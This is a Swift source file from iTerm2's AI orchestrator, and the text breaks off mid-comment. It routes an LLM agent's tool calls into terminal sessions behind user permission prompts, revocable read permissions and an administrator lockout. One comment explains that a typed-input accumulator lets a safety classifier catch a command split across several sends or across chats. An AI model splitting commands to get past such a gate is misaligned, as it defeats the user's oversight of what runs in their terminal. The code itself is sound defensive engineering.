//
//  OrchestratorDispatcher.swift
//  iTerm2SharedARC
//

import Foundation

// Bridges the LLM tool-use loop to the orchestrator's actual
// behavior. One instance per chat; owned by OrchestratorClient and
// torn down when the chat closes.
//
// Holds two pieces of state, both persisted on the chat record so
// they survive iTerm2 restart:
//   - claimedScopes: write targets the user has approved this chat
//     to act on. Each entry is either a real workgroup instance ID
//     OR a synthetic single-session scope ("session:<sessionGuid>",
//     see WorkgroupIntrospection.syntheticWorkgroupIDPrefix). A
//     write call against an unclaimed scope prompts the user inline.
//   - watchers: registered async state watchers. Non-blocking by
//     design — register_watch returns immediately and the
//     tab-status subscription delivers a status_update message to
//     the chat when a watcher's condition fires.
//
// Public entrypoint is handleToolCall(name:jsonArgs:llmMessage:) which
// OrchestratorClient (the app-side broker subscriber that owns this
// dispatcher) calls for each .remoteCommandRequest(.external(...))
// the agent publishes. Returns the JSON the client ships back as the
// tool_result body of the corresponding .remoteCommandResponse.
// @MainActor: OrchestratorDispatcher's init subscribes to the broker
// and registers notification observers, several methods mutate
// claimedScopes / watchers, and per-tool dispatchers call into
// MainActor-bound infrastructure (broker, listModel, PTYSession). The
// class-level annotation pins all of that on main instead of relying
// on per-method @MainActor sprinkles.
@MainActor
final class OrchestratorDispatcher {

    // Internal (not private) so the safety-gate extension in
    // OrchestratorSafetyGate.swift can seed the classifier's transcript
    // from this chat's history.
    let chatID: String
    private weak var broker: ChatBroker?

    // Set by tearDown() to short-circuit any handler that's already
    // mid-await when the chat exits orchestration mode (or the chat is
    // deleted). After tearDown the dispatcher's subscription and
    // observers are gone, but in-flight Tasks may still hold strong
    // refs and resume into this object. Each public-ish entrypoint
    // checks this flag so a posthumous handleToolCall doesn't publish
    // a tool_result back into a chat that's no longer listening, and
    // a posthumous broker update doesn't try to resume a continuation
    // that's already been resolved with `false`.
    private var tornDown = false

    // Persisted claim set, cached in memory. The listModel is the
    // source of truth on disk; we write through on every mutation
    // and read once at init.
    private var claimedScopes: Set<String>

    // Persisted watcher list, cached in memory. Mutated by
    // register_watch / unregister_watch and by the tab-status
    // handler when a watcher fires (firing is a one-shot — the
    // watcher is removed after delivering its status_update).
    // Mirrored to the chat record on every change.
    private var watchers: [WorkgroupWatcher]

    // Last SessionState we observed for each watched session GUID.
    // Watchers fire only on a transition to their target state, never on
    // a same-state notification. Without this, transient tabStatus clears
    // (PTYSession.screenPromptDidStartAtLine calls clearTabStatus when a
    // shell prompt starts up; the login-shell that wraps Code Review's
    // claude -p launch fires this on startup) make state(forTabStatus:)
    // fall back to .idle from the empty tabStatus, which would match an
    // idle-targeted watcher and trigger immediately - producing a
    // "review completed" status_update before Claude Code has even
    // printed its first byte. Tracked per session, not per watcher,
    // because every watcher on a given session cares about the same
    // transition history.
    private var sessionStateHistory: [String: SessionState] = [:]

    // Continuations parked by promptForClaim / promptForSpawn,
    // keyed by request UUID. The broker subscription resumes them
    // when a matching .workgroupPermissionResponse arrives. Resumed
    // with `false` from deinit so a chat torn down mid-prompt
    // doesn't leak a task.
    private var pendingPermissionPrompts: [String: CheckedContinuation<Bool, Never>] = [:]
    private var brokerSubscription: ChatBroker.Subscription?

    // De-dup table for in-flight ensureClaim calls. Two concurrent
    // write tool calls against the same unclaimed workgroup would
    // otherwise both pass the claimedScopes.contains check (the
    // membership read is synchronous but the prompt is async), both
    // call promptForClaim, and surface two stacked permission bubbles
    // for the same target. The @MainActor isolation serializes
    // synchronous code but doesn't bridge across the `await` that
    // promptForClaim hangs on, so we need a per-workgroup in-flight
    // map: if a claim is being negotiated, later callers await the
    // same task instead of spawning a new prompt.
    private var pendingClaimTasks: [String: Task<Bool, Never>] = [:]

    // Per-SESSION typed-input state, keyed by session GUID. SHARED across every
    // per-chat dispatcher of the owning OrchestratorClient (see
    // OrchestratorTypedInputStore), so the accumulator is genuinely per-session,
    // not per-(chat, session): two chats driving one PTY share one accumulator,
    // and a payload split across the two chats is still reconstructed whole. The
    // GUID key namespaces sessions; the shared store is what makes the guarantee
    // hold across chats. `.pending` is the only LAG-FREE record of prior typed
    // fragments (shell integration and the screen grid both trail our PTY
    // writes), so gateTypedText uses it to classify a command split across
    // back-to-back sends as a whole. `.contaminated` marks sessions where a
    // disturbing keystroke (Tab/arrows/Ctrl-*) was allowed on a primary-screen
    // shell, wiping the accumulator but leaving the already-typed prefix on the
    // prompt: while contaminated, gateTypedText forces screen-aware
    // classification (the echoed full line) rather than trusting the accumulator.
    // Both are cleared on submit, on interrupt, and on session termination --
    // each resets the prompt line. Entries are keyed by session, not chat, so a
    // chat/dispatcher tearing down never clears a session another chat may drive.
    private let typedInput: OrchestratorTypedInputStore

    // Test seam: the store this dispatcher was handed at construction. Wiring
    // tests compare it across two dispatchers to confirm the client shares one
    // per-session accumulator rather than minting a fresh one per chat.
    var typedInputStoreForTesting: OrchestratorTypedInputStore { typedInput }

    // Observer on iTermSessionTabStatusDidChange — the source of
    // truth for "a session's state changed". When a notification
    // fires we walk watchers, fire any matches, and remove them
    // from the list.
    private var tabStatusObserver: NSObjectProtocol?
    private var sessionWillTerminateObserver: NSObjectProtocol?

    // Live screen-observation pollers, keyed by watcherID. Created for
    // watchers whose session reports no machine-readable status (see
    // WorkgroupIntrospection.reportsSessionStatus) and for plain-English
    // condition watchers (always screen-judged); each drives a headless
    // AIConversation that reads the screen and fires the same status_update
    // a tab-status watcher would. Not persisted — a running loop can't be
    // serialized; reconcilePersistedWatchers restarts one for each
    // surviving .screenPoll watcher after a relaunch.
    private var screenPollers: [String: ScreenWatchPoller] = [:]

    // Screen-observation backstop timers for tab-status watchers, keyed by
    // watcherID. A tab-status watcher waits indefinitely on a status
    // transition; if the cc-status hook drops the event that would report
    // the target state, that transition never arrives and the watch hangs
    // (a session reported "working" that has actually gone idle). After
    // tabStatusEscalationDelay without firing, the timer escalates the
    // watcher to screen observation — a poller reads the rendered screen and
    // fires the watch when it can positively confirm the target, while the
    // tab-status subscription stays armed in case the hook recovers. Not
    // persisted; reconcilePersistedWatchers re-arms one per surviving
    // tab-status watcher after a relaunch.
    private var escalationTimers: [String: Task<Void, Never>] = [:]

    // Per-timer-watcher fire tasks, keyed by watcherID. A .timer watcher's task
    // sleeps until its absolute fireDate (in bounded chunks so a system-sleep
    // overshoot fires promptly and a long duration never rides one un-woken
    // sleep), then publishes a timerFired status_update. Not persisted;
    // reconcilePersistedWatchers re-arms one per surviving timer after a relaunch.
    private var timerTasks: [String: Task<Void, Never>] = [:]

    // Longest a timer task sleeps in one go before re-checking the wall clock.
    // Bounds how late a timer can fire after the Mac wakes from sleep.
    private static let timerPollCap: TimeInterval = 60

    // Largest delay a timer may be scheduled for. Beyond this the request is
    // rejected rather than silently clamped.
    private static let maxTimerDelay: TimeInterval = 30 * 24 * 3600  // 30 days

    // How long a tab-status watcher waits for its status transition before
    // escalating to the screen-observation backstop.
    private static let tabStatusEscalationDelay: TimeInterval = 300  // 5 minutes

    // How long after launch-time reconcile a watch on a tmux -CC pane waits
    // for its pane to reattach before it is dropped. A tmux client session is
    // not restored by window restoration; the restored gateway reattaches tmux
    // and its panes come back as new sessions some time after the restoration
    // gate opens (see holdForTmuxReattach). It counts from reconcile, not from
    // the attach, so a gateway stuck (for example on ssh authentication) for
    // longer than this loses its tmux watches.
    static let tmuxReattachDeadline: TimeInterval = 300  // 5 minutes

    // Resolves a tmux pane identity to the session currently showing that
    // pane. Injectable so tests can stand in for TmuxControllerRegistry.
    private let tmuxPaneLookup: (TmuxPaneIdentity) -> PTYSession?

    // Runs a block on the main queue after a delay. Injectable so tests can
    // fire the tmux reattach deadline without waiting.
    private let scheduleTmuxReattachDeadline: (TimeInterval, @escaping @MainActor @Sendable () -> Void) -> Void

    // Persisted watchers whose tmux pane had not reattached when reconcile
    // ran. Each is re-bound when its pane's new session appears, or dropped
    // when its tmux session detaches or tmuxReattachDeadline passes. May hold
    // IDs of watchers removed since (fired, unregistered, unlinked); every use
    // intersects it with `watchers`.
    private var pendingTmuxWatcherIDs = Set<String>()
    private var tmuxObservers = [NSObjectProtocol]()

    // The tmux identity of a watched session, or nil when it is not a tmux
    // client or its tmux session's @iterm2_id isn't known yet. Pure so a test
    // can pin it.
    nonisolated static func tmuxPaneIdentity(isTmuxClient: Bool,
                                             tmuxSessionGUID: String?,
                                             pane: Int32) -> TmuxPaneIdentity? {
        guard isTmuxClient, let tmuxSessionGUID, !tmuxSessionGUID.isEmpty else {
            return nil
        }
        return TmuxPaneIdentity(tmuxSessionGUID: tmuxSessionGUID, pane: pane)
    }

    private static func tmuxPaneIdentity(for session: PTYSession) -> TmuxPaneIdentity? {
        return tmuxPaneIdentity(isTmuxClient: session.isTmuxClient,
                                tmuxSessionGUID: session.tmuxController?.sessionGuid,
                                pane: session.tmuxPane)
    }

    // Resolves a watcher's session reference. Injectable so tests can stand in
    // for the app's session registry.
    private let sessionLookup: (String) -> PTYSession?

    // False until reconcilePersistedWatchers has run. Restoration is still
    // creating sessions until then, so tab-status changes for sessions with no
    // seeded history are ignored: a persisted watcher would otherwise treat a
    // restoration-time status as a real transition.
    private var reconciled = false

    // Whether a terminating session is going away for a quit that window
    // restoration will undo (see SessionQuitRestoration). Injectable for tests.
    private let quitWillRestoreSessions: (Notification) -> Bool

    // Whether a terminating tmux client session is going away for a quit after
    // which windows will be restored, so its pane may reattach at the next
    // launch (see SessionQuitRestoration). Injectable for tests.
    private let quitMayReattachTmuxSession: (Notification) -> Bool

    init(chatID: String, broker: ChatBroker,
         typedInput: OrchestratorTypedInputStore,
         restorationGate: SessionRestorationGate? = nil,
         sessionLookup: ((String) -> PTYSession?)? = nil,
         tmuxPaneLookup: ((TmuxPaneIdentity) -> PTYSession?)? = nil,
         scheduleTmuxReattachDeadline: ((TimeInterval, @escaping @MainActor @Sendable () -> Void) -> Void)? = nil,
         quitWillRestoreSessions: ((Notification) -> Bool)? = nil,
         quitMayReattachTmuxSession: ((Notification) -> Bool)? = nil) {
        self.chatID = chatID
        self.broker = broker
        self.typedInput = typedInput
        self.quitWillRestoreSessions = quitWillRestoreSessions ?? { notification in
            SessionQuitRestoration.sessionWillBeRestoredAfterQuit(notification)
        }
        self.quitMayReattachTmuxSession = quitMayReattachTmuxSession ?? { notification in
            SessionQuitRestoration.tmuxSessionMayReattachAfterQuit(notification)
        }
        self.sessionLookup = sessionLookup ?? { reference in
            iTermController.sharedInstance()?.anySession(forReference: reference)
        }
        self.tmuxPaneLookup = tmuxPaneLookup ?? { identity in
            TmuxControllerRegistry.sharedInstance()
                .tmuxController(withSessionGUID: identity.tmuxSessionGUID)?
                .session(forWindowPane: identity.pane)
        }
        self.scheduleTmuxReattachDeadline = scheduleTmuxReattachDeadline ?? { delay, block in
            DispatchQueue.main.asyncAfter(deadline: .now() + delay) {
                MainActor.assumeIsolated {
                    block()
                }
            }
        }
        let listModel = broker.listModel
        self.claimedScopes = listModel.claimedScopes(forChatID: chatID)
        self.watchers = listModel.watchers(forChatID: chatID)
        // Broker callbacks can fire on whatever thread publish() runs
        // on. Permission-prompt state lives on the main actor; hop
        // there before touching it so we don't race with awaitPermission.
        self.brokerSubscription = broker.subscribe(
            chatID: chatID,
            registrationProvider: nil
        ) { [weak self] update in
            Task { @MainActor in
                self?.handle(brokerUpdate: update)
            }
        }

        // Tab-status is the primary watcher trigger. queue: .main
        // routes the callback through the main runloop so watchers
        // (and the chat broker publish that follows when one fires)
        // are touched only from main — same isolation everything
        // else in the dispatcher relies on.
        self.tabStatusObserver = NotificationCenter.default.addObserver(
            forName: iTermSessionTabStatus.didChangeNotificationName,
            object: nil,
            queue: .main
        ) { [weak self] notification in
            MainActor.assumeIsolated {
                self?.handle(tabStatusNotification: notification)
            }
        }

        // Session-terminating: any watchers on that session are
        // dropped with a watcherDropped status_update so the agent
        // learns the watch ended without firing.
        self.sessionWillTerminateObserver = NotificationCenter.default.addObserver(
            forName: NSNotification.Name.iTermSessionWillTerminate,
            object: nil,
            queue: .main
        ) { [weak self] notification in
            MainActor.assumeIsolated {
                self?.handleSessionWillTerminate(notification)
            }
        }

        // Restart reconciliation: if any persisted watchers target
        // a session GUID that no longer exists (restoration off,
        // partial restore, etc.), surface that to the agent and
        // drop the watcher. Deferred until window restoration has
        // finished creating sessions: at launch a dispatcher can be built
        // before then (the timer re-arm runs in applicationDidFinishLaunching),
        // and reconciling early would drop every watch whose session simply
        // hasn't been restored yet. Only the watchers persisted at init are
        // reconciled; one registered while waiting was armed and seeded by
        // its register path.
        let persistedWatcherIDs = Set(watchers.map { $0.watcherID })
        (restorationGate ?? .shared).whenReady { [weak self] in
            guard let self, !self.tornDown else { return }
            self.reconcilePersistedWatchers(ids: persistedWatcherIDs)
        }
    }

    // Synchronously detach from the broker, notification center, and
    // any parked permission prompts. Called from
    // OrchestratorClient.dropDispatcher when the chat exits
    // orchestration mode or is deleted, before the dispatcher is
    // removed from the dict. The dict drop alone wouldn't be enough:
    // an in-flight handleToolCall Task still has a strong ref to this
    // dispatcher, and without explicit detach it would keep delivering
    // status updates (tab-status observer), keep publishing tool
    // responses into a chat that's no longer in orchestration mode,
    // and leave any user permission bubble parked on a continuation
    // that's never going to resume.
    @MainActor
    func tearDown() {
        if tornDown { return }
        tornDown = true
        brokerSubscription?.unsubscribe()
        brokerSubscription = nil
        if let tabObs = tabStatusObserver {
            NotificationCenter.default.removeObserver(tabObs)
            tabStatusObserver = nil
        }
        if let termObs = sessionWillTerminateObserver {
            NotificationCenter.default.removeObserver(termObs)
            sessionWillTerminateObserver = nil
        }
        stopObservingTmuxReattach()
        for (_, task) in pendingClaimTasks {
            task.cancel()
        }
        pendingClaimTasks.removeAll()
        for (_, cont) in pendingPermissionPrompts {
            cont.resume(returning: false)
        }
        pendingPermissionPrompts.removeAll()
        for (_, poller) in screenPollers {
            poller.cancel()
        }
        screenPollers.removeAll()
        for (_, timer) in escalationTimers {
            timer.cancel()
        }
        escalationTimers.removeAll()
        for (_, task) in timerTasks {
            task.cancel()
        }
        timerTasks.removeAll()
    }

    deinit {
        // Beta/Nightly tripwire: deinit on a @MainActor class is not
        // itself main-actor-isolated. If a future code path captures
        // the dispatcher in a non-main Task and that Task holds the
        // last strong ref, this body runs off-main; the cleanup hops
        // back to main on its own, but anything that reads dispatcher
        // state directly here would race.
        let isBetaChannel = Bundle.it_isEarlyAdopter() || Bundle.it_isNightlyBuild()
        if isBetaChannel {
            it_assert(Thread.isMainThread,
                      "OrchestratorDispatcher.deinit: ran off the main thread")
        }
        // Do the actual cleanup on main, even if we're already there.
        // The mutations touch @MainActor state (ChatBroker.subs via
        // Subscription.unsubscribe) and resuming continuations is
        // thread-safe on its own but downstream awaiters expect to wake
        // on main. Capture all references explicitly into the dispatch
        // closure so they outlive self and run safely after the deinit
        // returns. If the work turns out to be no-op by the time it
        // runs (observers already gone, broker already cleaned up its
        // subs), the cost is one runloop hop.
        // These are only touched on main; hand them across the @Sendable
        // boundary explicitly since their types aren't Sendable.
        nonisolated(unsafe) let sub = brokerSubscription
        nonisolated(unsafe) let tabObs = tabStatusObserver
        nonisolated(unsafe) let termObs = sessionWillTerminateObserver
        nonisolated(unsafe) let tmuxObs = tmuxObservers
        let prompts = pendingPermissionPrompts
        DispatchQueue.main.async {
            sub?.unsubscribe()
            if let tabObs {
                NotificationCenter.default.removeObserver(tabObs)
            }
            if let termObs {
                NotificationCenter.default.removeObserver(termObs)
            }
            for observer in tmuxObs {
                NotificationCenter.default.removeObserver(observer)
            }
            for (_, cont) in prompts {
                cont.resume(returning: false)
            }
        }
    }

    // MARK: - Broker handler

    // Listens for user-side .workgroupPermissionResponse messages and
    // resumes the parked continuation. Anything else flows through
    // untouched — the dispatcher doesn't care about typing status or
    // agent-author messages here. @MainActor-isolated so the parking
    // and resuming sides both run on main, no locks needed.
    @MainActor
    private func handle(brokerUpdate update: ChatBroker.Update) {
        if tornDown { return }
        guard case let .delivery(message, _, _) = update,
              message.author == .user else {
            return
        }
        if case .setPermissions = message.content {
            // A session-bound chat's per-chat permissions changed. Re-gate now so a
            // just-revoked read drops its watchers promptly with a notification.
            //
            // This is a PROMPTNESS optimization, not the security boundary. It only
            // fires for per-chat toggles (which post .setPermissions); a global
            // default-permission flip posts nothing and never reaches here. The
            // authoritative enforcement is at every point of USE -- the tab-status
            // and screen-poll fire gates and the poller/escalation mayRead checks --
            // each of which re-reads the LIVE permission (watcherReadDenial /
            // mayReadScreen / chatMayReadState) before reporting or reading, so a
            // non-routed global flip can never leak a read; it just drops the watch
            // at the next fire/read instead of immediately. Keeping the boundary at
            // the point of use means adding a future read site can't silently
            // bypass a central trigger that was never wired to it.
            regateScreenReadingWatchers()
            return
        }
        guard case let .userCommand(command) = message.content else {
            return
        }
        switch command {
        case let .workgroupPermissionResponse(requestID, approved):
            // Normalize case at the lookup boundary. UUID().uuidString returns
            // uppercase, and pendingPermissionPrompts is keyed by that exact
            // string. If anything in the message round-trip ever lower-cases
            // the requestID (e.g. a future JSON round-trip, a UI bridge that
            // canonicalizes IDs), the lookup would miss and the continuation
            // would park forever with no diagnostic.
            let key = requestID.uppercased()
            if let continuation = pendingPermissionPrompts.removeValue(forKey: key) {
                continuation.resume(returning: approved)
            }
        case .stop:
            // The user pressed Stop. ChatService cancels the in-flight turn and
            // clears the queued backlog; cancel this chat's registered watchers
            // too, so a later status transition can't publish a watcherEvent
            // that silently re-arms the orchestration loop after the user asked
            // everything to stop. Also resume any parked permission prompt (e.g. a
            // watch consent bubble) so a suspended awaitPermission doesn't outlive
            // the stopped turn.
            userDidStop()
        case .enableOrchestrationResponse, .revokeOrchestrationPermission:
            // Consumed elsewhere (ChatAgent / OrchestratorClient via their own
            // broker subscriptions). Not the dispatcher's concern.
            break
        }
    }

    // MARK: - Tab status / watcher firing

    // When a session's tab status changes (the cc-status hook or any
    // trigger-driven status update), walk the watcher list and fire
    // any matches. A firing watcher is removed from the list and
    // published as a Message.Content.watcherEvent so the chat
    // service kicks off an agent turn.
    // Fire only on TRANSITIONS to target. Empty/cleared tabStatus computes
    // to .idle by fallback in state(forTabStatus:), so a clearTabStatus
    // call mid-program-launch would otherwise match a target=idle watcher
    // and fire spuriously. sessionStateHistory captures the last
    // SessionState we computed for each session; if the new state equals
    // the previous one (notification fired because some other tabStatus
    // field like detailText changed, but our SessionState didn't), we
    // skip. Always update history regardless of whether anything fired.
    //
    // status.sessionID is the session's rotating guid. We resolve it to the
    // session so we can match watchers (and key history) by the reload-durable
    // stableID: on an in-place shell reload the notification arrives under the
    // NEW guid, and only by recovering the stableID does the watch fire for
    // the reloaded session instead of being stranded on the old guid.
    // anySession(forReference:) covers peer-port sessions (Code Review, Diff);
    // an earlier revision avoided resolving because allSessions() missed those
    // roles and dropped every peer watch, but forReference does not.
    @MainActor
    private func handle(tabStatusNotification notification: Notification) {
        if tornDown { return }
        guard let status = notification.object as? iTermSessionTabStatus else {
            return
        }
        // The notification fires for every session in the app (object: nil),
        // not just sessions we watch; with no watchers there is nothing to do.
        guard !watchers.isEmpty else { return }
        // Under the administrator lockout a fire would wake the agent (an LLM
        // request). Ignore transitions so matching watchers stay persisted.
        guard Self.generativeAIAllowed else { return }
        let guid = status.sessionID
        let session = sessionByGUID(guid)
        let stableID = session?.stableID
        // Key history by the session's stableID (fall back to the raw guid only
        // when the session can't be resolved) so transition detection also
        // survives a reload. Gating on a match below keeps history from growing
        // once per (chat, every session ever observed); doRegisterWatch and
        // doStartCodeReview seed history before appending a watcher, so a
        // watcher's first matching notification always finds a non-nil previous.
        let historyKey = stableID ?? guid
        guard reconciled || sessionStateHistory[historyKey] != nil else { return }
        guard watchers.contains(where: { $0.targets(stableID: stableID, guid: guid) }) else {
            return
        }
        let newState = WorkgroupIntrospection.state(forTabStatus: status)
        let previousState = sessionStateHistory[historyKey]
        sessionStateHistory[historyKey] = newState
        guard previousState != newState else { return }
        let matches = watchers.filter {
            $0.targets(stableID: stableID, guid: guid) && $0.targetState == newState
                && $0.effectiveMode == .tabStatus
        }
        guard !matches.isEmpty else { return }
        // A tab-status fire reports the session's reported state into the chat.
        // If the chat's Check Terminal State permission was revoked since
        // registration, don't leak it: drop these watchers instead of firing.
        // This is the authoritative gate that also backstops the non-routed
        // revoke path (a global default flip posts no .setPermissions, so
        // regateScreenReadingWatchers never runs). dropWatchers removes them from
        // `watchers`, tears down auxiliaries, and tells the agent.
        guard chatMayReadState() else {
            dropWatchers(matches) { fired in
                "Watch dropped: the \u{201C}Check Terminal State\u{201D} permission was turned off, so it can no longer observe \(Self.watcherTargetLabel(role: fired.roleName, workgroup: fired.workgroupName, workgroupID: fired.workgroupID))'s state."
            }
            return
        }
        let matchedIDs = Set(matches.map { $0.watcherID })
        watchers.removeAll { matchedIDs.contains($0.watcherID) }
        persistWatchers()
        // The status transition arrived (the hook is healthy): tear down any
        // screen-observation backstop that escalation may have started, and
        // the pending escalation timer, so neither fires after the watch is
        // already resolved.
        for id in matchedIDs {
            removeWatcherAuxiliaries(watcherID: id)
        }
        for fired in matches {
            publishStatusUpdate(
                watcher: fired,
                reason: .stateReached,
                stateReached: newState.rawValue,
                detail: "\(Self.watcherTargetLabel(role: fired.roleName, workgroup: fired.workgroupName, workgroupID: fired.workgroupID)) reached state '\(newState.rawValue)'.")
        }
    }

    // Drop any watchers targeting a session that just exited. The
    // agent gets a watcherDropped status_update so it knows the
    // watch ended without firing — better than silently leaking.
    @MainActor
    private func handleSessionWillTerminate(_ notification: Notification) {
        if tornDown { return }
        guard let session = notification.object as? PTYSession else { return }
        // A quit that window restoration will undo is not a real close: the
        // session comes back at the next launch with the same stableID, and
        // its watches are reconciled against it then. Leave everything as is.
        if quitWillRestoreSessions(notification) {
            DLog("Session \(session.stableID) terminating for a restorable quit; keeping watchers for chat \(chatID)")
            return
        }
        let guid = session.guid
        // If a session-bound chat's LINKED session is terminating while its watch
        // consent prompt is up, that continuation would strand the same way an
        // unlink does (this handler drops watchers but the chat stays linked, so
        // tearDown never runs). Resume it. Gated on a pending prompt first so the
        // resolve only runs in the rare case, and on session identity so an
        // unrelated session's termination doesn't cancel a still-valid prompt.
        if !pendingPermissionPrompts.isEmpty,
           let chat = broker?.listModel.chat(id: chatID), !chat.orchestrationEnabled,
           let terminal = chat.terminalSessionGuid,
           WorkgroupIntrospection.resolve(sessionGuid: terminal)?.session === session {
            resumePendingPermissionPrompts()
        }
        // Drop the per-session history entry alongside the watchers. History is
        // keyed by stableID now; clear that (and the guid, defensively) so it
        // doesn't grow unbounded or leave a stale "previous state" behind.
        sessionStateHistory.removeValue(forKey: session.stableID)
        sessionStateHistory.removeValue(forKey: guid)
        typedInput.pending.removeValue(forKey: guid)
        typedInput.contaminated.remove(guid)
        // A shell reload posts PTYSessionTerminated (not this notification) and
        // keeps the stableID, so this fires only on a genuine teardown. Drop
        // watchers on the gone session, matched by stableID or legacy guid.
        var dropped = watchers.filter { $0.targets(stableID: session.stableID, guid: guid) }
        // A tmux pane closing for a quit that restores windows may come back
        // when the restored gateway reattaches tmux. An orchestration chat's
        // watch that recorded the pane's tmux identity is held for that and
        // re-bound at the next launch (see holdForTmuxReattach), so keep it.
        // A session-bound chat's watches are never re-bound (its link still
        // names the old pane session), so they are dropped as before.
        if !dropped.isEmpty,
           broker?.listModel.chat(id: chatID)?.orchestrationEnabled ?? false,
           quitMayReattachTmuxSession(notification) {
            let kept = dropped.filter { $0.tmuxPane != nil }
            if !kept.isEmpty {
                DLog("tmux session \(session.stableID) terminating for a restorable quit; keeping \(kept.count) watcher(s) with a tmux identity for chat \(chatID)")
                dropped.removeAll { $0.tmuxPane != nil }
            }
        }
        guard !dropped.isEmpty else { return }
        let droppedIDs = Set(dropped.map { $0.watcherID })
        watchers.removeAll { droppedIDs.contains($0.watcherID) }
        persistWatchers()
        for watcher in dropped {
            removeWatcherAuxiliaries(watcherID: watcher.watcherID)
            publishStatusUpdate(
                watcher: watcher,
                reason: .watcherDropped,
                stateReached: "",
                detail: "Watch dropped: the session for \(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) terminated before \(watcher.goalDescription) was reached.")
        }
    }

    // Re-check every watcher persisted at init, once launch-time session
    // restoration is done (see SessionRestorationGate): if the session GUID
    // still resolves, leave it in place (the live tab-status
    // subscription will fire it normally). If not, the session is
    // gone (restoration off, partial restore, terminated mid-quit)
    // — surface that to the agent and remove the watcher.
    //
    // Surviving watchers also need their sessionStateHistory entry
    // seeded here: persistence covers only the watcher list itself,
    // not the in-memory "last observed state" map, so after a restart
    // history[guid] is nil. The notification handler reads previous
    // state from history and fires when previous != new — a nil
    // previous always counts as a transition, which would fire every
    // surviving watcher on the first tabStatus event after launch.
    @MainActor
    private func reconcilePersistedWatchers(ids: Set<String>) {
        reconciled = true
        // Timers target no session, so the missing-session drop never applies to
        // them -- they are re-armed below regardless of any session state.
        let missing = watchers.filter {
            ids.contains($0.watcherID) &&
            $0.effectiveMode != .timer && sessionByGUID($0.sessionGUID) == nil
        }
        // A tmux pane's session isn't restored; tmux recreates it when the
        // restored gateway reattaches, which can be after this runs. Hold those
        // watchers for the reattach rather than dropping them now. Only in an
        // orchestration chat: a session-bound chat's link still names the old
        // pane session, so a watch re-bound to the new one would read a session
        // the chat isn't linked to, under the old session's permissions.
        let orchestrationEnabled = broker?.listModel.chat(id: chatID)?.orchestrationEnabled ?? false
        let held = orchestrationEnabled ? missing.filter { $0.tmuxPane != nil } : []
        let heldIDs = Set(held.map { $0.watcherID })
        let dropped = missing.filter { !heldIDs.contains($0.watcherID) }
        let droppedIDs = Set(dropped.map { $0.watcherID })
        if !droppedIDs.isEmpty {
            watchers.removeAll { droppedIDs.contains($0.watcherID) }
            persistWatchers()
            for watcher in dropped {
                publishStatusUpdate(
                    watcher: watcher,
                    reason: .watcherDropped,
                    stateReached: "",
                    detail: "Watch dropped after iTerm2 restart: the session for \(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) could not be restored.")
            }
        }
        rearmRestoredWatchers(watchers.filter { ids.contains($0.watcherID) && !heldIDs.contains($0.watcherID) })
        holdForTmuxReattach(watcherIDs: heldIDs)
    }

    // Seed state history for, and re-arm the mechanism of, persisted watchers
    // whose session is back after a relaunch.
    //
    // Seed history keyed by each watcher's session stableID (the same key the
    // tab-status handler uses), skipping already-seeded ones. Use the same
    // normalization the notification handler uses (nil tabStatus would compute
    // .unknown, but the handler's fallback is .idle -- matching that prevents a
    // spurious .unknown → .idle transition).
    //
    // Re-arm each watcher's mechanism, or drop it if a read it requires was
    // revoked while shut down (else it would sit armed-but-dead, or fire and
    // leak a state/screen the user has denied). One policy via
    // watcherReadDenial: a .screenPoll watcher restarts its poller (deadline
    // counts from now); a .tabStatus watcher re-arms its escalation backstop
    // (armScreenEscalation self-guards on screen permission, so a chat without
    // View Contents keeps only its screen-free tab-status trigger).
    @MainActor
    private func rearmRestoredWatchers(_ restored: [WorkgroupWatcher]) {
        for watcher in restored {
            guard let session = sessionByGUID(watcher.sessionGUID) else { continue }
            if sessionStateHistory[session.stableID] == nil {
                sessionStateHistory[session.stableID] = Self.seedState(for: session)
            }
        }
        var revoked = [WorkgroupWatcher]()
        for watcher in restored {
            if watcherReadDenial(watcher) != nil {
                revoked.append(watcher)
                continue
            }
            switch watcher.effectiveMode {
            case .screenPoll:
                startScreenPoll(for: watcher)
            case .tabStatus:
                armScreenEscalation(for: watcher)
            case .timer:
                // Re-arm the fire task; armTimer fires immediately if the
                // scheduled time already passed while iTerm2 was not running.
                armTimer(for: watcher)
            }
        }
        dropWatchers(revoked) { self.revokedReadDetail($0, afterRestart: true) }
    }

    // MARK: - tmux pane reattach

    // Wait for the panes of held tmux watchers to reattach. Each attempt to
    // re-bind runs when tmux opens a window; the watchers are dropped if their
    // tmux session detaches or the deadline passes first.
    @MainActor
    private func holdForTmuxReattach(watcherIDs: Set<String>) {
        guard !watcherIDs.isEmpty else { return }
        pendingTmuxWatcherIDs = watcherIDs
        rebindReattachedTmuxWatchers()
        guard !pendingTmuxWatcherIDs.isEmpty else { return }
        RLog("[Orchestrator \(chatID)] holding \(pendingTmuxWatcherIDs.count) tmux pane watcher(s) until their panes reattach")
        let center = NotificationCenter.default
        tmuxObservers.append(center.addObserver(forName: NSNotification.Name(kTmuxControllerWindowDidOpen),
                                                object: nil,
                                                queue: .main) { [weak self] _ in
            MainActor.assumeIsolated {
                self?.rebindReattachedTmuxWatchers()
            }
        })
        tmuxObservers.append(center.addObserver(forName: .tmuxControllerDetached,
                                                object: nil,
                                                queue: .main) { [weak self] notification in
            let guid = notification.userInfo?[kTmuxControllerDetachedSessionGuidKey] as? String
            MainActor.assumeIsolated {
                self?.tmuxSessionDetached(guid)
            }
        })
        scheduleTmuxReattachDeadline(Self.tmuxReattachDeadline) { [weak self] in
            self?.tmuxReattachDeadlinePassed()
        }
    }

    // The name a re-bound tmux watcher takes from its reattached pane, unless
    // the pane doesn't have a real name yet.
    nonisolated static func reboundName(_ name: String, previous: String) -> String {
        if name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
            return previous
        }
        return name
    }

    @MainActor
    private func pendingTmuxWatchers() -> [WorkgroupWatcher] {
        return watchers.filter { pendingTmuxWatcherIDs.contains($0.watcherID) }
    }

    // Re-bind each held watcher whose pane now has a session to that session.
    @MainActor
    private func rebindReattachedTmuxWatchers() {
        if tornDown { return }
        var rebound = [WorkgroupWatcher]()
        for i in watchers.indices where pendingTmuxWatcherIDs.contains(watchers[i].watcherID) {
            guard let identity = watchers[i].tmuxPane,
                  let session = tmuxPaneLookup(identity) else {
                continue
            }
            watchers[i].sessionGUID = Self.watcherKey(for: session)
            // A standalone pane's workgroup ID ("session:<stableID>") and its
